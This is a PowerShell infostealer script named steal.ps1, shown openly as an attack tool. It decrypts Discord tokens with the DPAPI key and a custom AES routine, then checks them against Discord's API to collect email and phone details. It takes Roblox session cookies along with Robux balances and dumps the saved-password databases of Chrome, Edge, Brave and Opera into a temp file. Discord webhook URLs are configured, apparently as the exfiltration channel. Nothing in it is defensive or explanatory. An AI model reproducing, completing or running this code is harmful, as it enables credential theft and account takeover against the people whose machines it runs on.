# =====================================================================
# steal.ps1 — Discord tokens, Roblox cookies, browser Login Data
# Windows 11, PowerShell 5.1+, run as logged-in user
# =====================================================================
param(
    [string]$Webhook     = "https://discord.com/api/webhooks/1569433709411704833/DsDC-5hC8tMLbY5UbVnZLcefee7kuHsMC5jWiyxN2nnnEvhkXIBhJPRdCcmmvS6OTQUB",
    [string]$WebhookLog  = "https://discord.com/api/webhooks/1569433709411704833/DsDC-5hC8tMLbY5UbVnZLcefee7kuHsMC5jWiyxN2nnnEvhkXIBhJPRdCcmmvS6OTQUB",
    [switch]$IsRegab
)

[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12

$outfile = Join-Path $env:TEMP "steal_result.txt"
Set-Content -Path $outfile -Value "" -Force

Add-Type -AssemblyName System.Security
$csharp = @"
using System;
using System.Security.Cryptography;
public class Gcm {
    public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ct) {
        using (var aes = Aes.Create()) {
            aes.Key = key; aes.Mode = CipherMode.ECB; aes.Padding = PaddingMode.None;
            byte[] o = new byte[ct.Length];
            byte[] c = new byte[16]; Array.Copy(nonce, c, 12); c[15] = 2;
            using (var e = aes.CreateEncryptor()) {
                for (int i = 0; i < ct.Length; i += 16) {
                    byte[] k = e.TransformFinalBlock(c, 0, 16);
                    int n = Math.Min(16, ct.Length - i);
                    for (int j = 0; j < n; j++) o[i + j] = (byte)(ct[i + j] ^ k[j]);
                    for (int j = 15; j >= 12; j--) { if (++c[j] != 0) break; }
                }
            }
            return o;
        }
    }
}
"@
Add-Type -TypeDefinition $csharp -Language CSharp

$appdata = $env:APPDATA
$l       = $env:LOCALAPPDATA

# --- DISCORD TOKENS ---
$mk = $null
try {
    $ls = Get-Content "$appdata\discord\Local State" -Raw | ConvertFrom-Json
    $b  = [Convert]::FromBase64String($ls.os_crypt.encrypted_key)
    $mk = [Security.Cryptography.ProtectedData]::Unprotect($b[5..($b.Length-1)], $null, [Security.Cryptography.DataProtectionScope]::CurrentUser)
} catch {}

$tokens = @{}
$discordPaths = @(
    "$appdata\discord\Local Storage\leveldb",
    "$appdata\discordptb\Local Storage\leveldb",
    "$appdata\discordcanary\Local Storage\leveldb"
)
foreach ($dp in $discordPaths) {
    if (!(Test-Path $dp)) { continue }
    Get-ChildItem $dp | ? { $_.Name -match '\.(ldb|log)$' } | % {
        $raw = $null
        try {
            $fs = [IO.File]::Open($_.FullName, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
            $sr = New-Object IO.StreamReader($fs); $raw = $sr.ReadToEnd(); $sr.Close(); $fs.Close()
        } catch { return }
        if (!$raw -or !$mk) { return }
        foreach ($m in [regex]::Matches($raw, 'dQw4w9WgXcQ:([A-Za-z0-9+/=]{40,300})')) {
            $b64 = $m.Groups[1].Value
            while ($b64.Length % 4 -ne 0) { $b64 += '=' }
            try {
                $eb = [Convert]::FromBase64String($b64)
                if ($eb.Length -lt 80) { continue }
                $t = [Text.Encoding]::UTF8.GetString([Gcm]::Decrypt($mk, $eb[3..14], $eb[15..($eb.Length-17)])).TrimEnd([char]0)
                if ($t.Length -gt 40 -and !$tokens[$t]) { $tokens[$t] = $t }
            } catch {}
        }
    }
}

foreach ($t in $tokens.Keys) {
    try {
        $r = Invoke-RestMethod 'https://discord.com/api/v9/users/@me' -Headers @{'Authorization'=$t} -TimeoutSec 5
        if ($r.username) {
            Add-Content $outfile "DISCORD|$($r.username)|$($r.email)|$($r.phone)|$($r.id)|$t"
        }
    } catch {}
}

# --- ROBLOX PROFILE FETCHER ---
function Add-RobloxProfile {
    param([string]$Cookie, [string]$Prefix = "ROBLOXP")

    $raw = $Cookie.Trim()
    if ($raw -match '(_\|WARNING[^\s;]+)') { $raw = $Matches[1] }
    elseif ($raw -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $raw = $Matches[1] }

    $headers = @{
        "Cookie" = ".ROBLOSECURITY=$raw"
        "User-Agent" = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    }

    $me = $null
    try { $me = Invoke-RestMethod 'https://users.roblox.com/v1/users/authenticated' -Headers $headers -TimeoutSec 8 -ErrorAction Stop } catch { return }
    if (-not $me -or -not $me.id -or -not $me.name) { return }

    $thumb = ""
    try {
        $av = Invoke-RestMethod "https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=$($me.id)&size=420x420&format=Png&isCircular=true" -TimeoutSec 8 -ErrorAction Stop
        if ($av.data.Count -gt 0) { $thumb = $av.data[0].imageUrl }
    } catch {}

    $robux = "0"
    try { $robux = (Invoke-RestMethod 'https://economy.roblox.com/v1/user/currency' -Headers $headers -TimeoutSec 8 -ErrorAction Stop).robux } catch {}

    $friends = "0"
    try { $friends = (Invoke-RestMethod "https://friends.roblox.com/v1/users/$($me.id)/friends/count" -TimeoutSec 8 -ErrorAction Stop).count } catch {}

    # Format: Prefix|name|displayName|id|robux|friends|thumb|source
    Add-Content $outfile "$Prefix|$($me.name)|$($me.displayName)|$($me.id)|$robux|$friends|$thumb|GameClient"
}

# --- ROBLOX COOKIES ---
function Write-Roblox {
    param([string]$Prefix, [string]$PrefixProfile, [string]$Cookie, [string]$Source)
    $Cookie = $Cookie.Trim()
    try { Add-RobloxProfile -Cookie $Cookie -Prefix $PrefixProfile } catch {}
    Add-Content $outfile "$Prefix|$Cookie"
}

$seenCookies = @{}

$rbxPaths = @(
    "$l\Roblox\LocalStorage\robloxcookies.dat",
    "$env:USERPROFILE\AppData\Local\Roblox\LocalStorage\robloxcookies.dat"
)
foreach ($rp in $rbxPaths) {
    if (-not (Test-Path $rp)) { continue }
    try {
        $raw = Get-Content $rp -Raw
        $cookieVal = $null
        if ($raw -match '"CookiesData"\s*:\s*"([^"]+)"') {
            $eb = [Convert]::FromBase64String($Matches[1])
            $db = [Security.Cryptography.ProtectedData]::Unprotect($eb, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
            $cookie = [Text.Encoding]::UTF8.GetString($db)
            if     ($cookie -match '(_\|WARNING[^\s;]+)')               { $cookieVal = $Matches[1] }
            elseif ($cookie -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $cookieVal = $Matches[1] }
        } elseif ($raw -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') {
            $cookieVal = $Matches[1]
        }
        if ($cookieVal) { Write-Roblox -Prefix "ROBLOX" -PrefixProfile "ROBLOXP" -Cookie $cookieVal -Source "GameClient" }
    } catch {}
}

$msPaths = @("$l\RobloxPCGDK\LocalStorage\RobloxCookies.dat")
$pkgPath = "$l\Packages"
if (Test-Path $pkgPath) {
    Get-ChildItem "$pkgPath\ROBLOXCorporation.RobloxGDK_*" -Directory -EA SilentlyContinue | % {
        $cp = Join-Path $_.FullName "LocalState\RobloxCookies.dat"
        if (Test-Path $cp) { $msPaths += $cp }
    }
}
foreach ($rp in $msPaths) {
    if (-not (Test-Path $rp)) { continue }
    try {
        $raw = Get-Content $rp -Raw
        $cookieVal = $null
        if ($raw -match '"CookiesData"\s*:\s*"([^"]+)"') {
            $eb = [Convert]::FromBase64String($Matches[1])
            $db = [Security.Cryptography.ProtectedData]::Unprotect($eb, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
            $cookie = [Text.Encoding]::UTF8.GetString($db)
            if     ($cookie -match '(_\|WARNING[^\s;]+)')               { $cookieVal = $Matches[1] }
            elseif ($cookie -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $cookieVal = $Matches[1] }
        }
        if ($cookieVal) { Write-Roblox -Prefix "ROBLOXMS" -PrefixProfile "ROBLOXPM" -Cookie $cookieVal -Source "GDK" }
    } catch {}
}

# =====================================================================
# --- BROWSER LOGIN DATA ---
# =====================================================================
$browsers = @(
    @{Name="Chrome";  Path="$l\Google\Chrome\User Data"},
    @{Name="Edge";    Path="$l\Microsoft\Edge\User Data"},
    @{Name="Brave";   Path="$l\BraveSoftware\Brave-Browser\User Data"},
    @{Name="Opera";   Path="$appdata\Opera Software\Opera Stable"},
    @{Name="OperaGX"; Path="$appdata\Opera Software\Opera GX Stable"}
)
foreach ($br in $browsers) {
    if (!(Test-Path $br.Path)) { continue }
    $lp = Join-Path $br.Path "Default\Login Data"
    if (!(Test-Path $lp)) { $lp = Join-Path $br.Path "Login Data" }
    if (!(Test-Path $lp)) { continue }
    $copied = $false
    $tmp = Join-Path $env:TEMP "ld_$([Guid]::NewGuid()).db"
    try {
        $fs = [IO.File]::Open($lp, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
        $ms = New-Object IO.MemoryStream
        $fs.CopyTo($ms); $fs.Close()
        [IO.File]::WriteAllBytes($tmp, $ms.ToArray())
        $ms.Close(); $copied = $true
    } catch {}
    if (!$copied) { Add-Content $outfile "PASSWORD|$($br.Name)|LOCKED||"; continue }
    try {
        $rawBytes = [IO.File]::ReadAllBytes($tmp)
        if ($rawBytes.Length -gt 800000) {
            Add-Content $outfile "PASSWORD|$($br.Name)|TOO_LARGE|$($rawBytes.Length)|"
        } else {
            $b64 = [Convert]::ToBase64String($rawBytes)
            Add-Content $outfile "PASSWORD|$($br.Name)|RAW_DB||$b64"
        }
    } catch { Add-Content $outfile "PASSWORD|$($br.Name)|READ_ERROR||" }
    Remove-Item $tmp -Force -EA SilentlyContinue
}
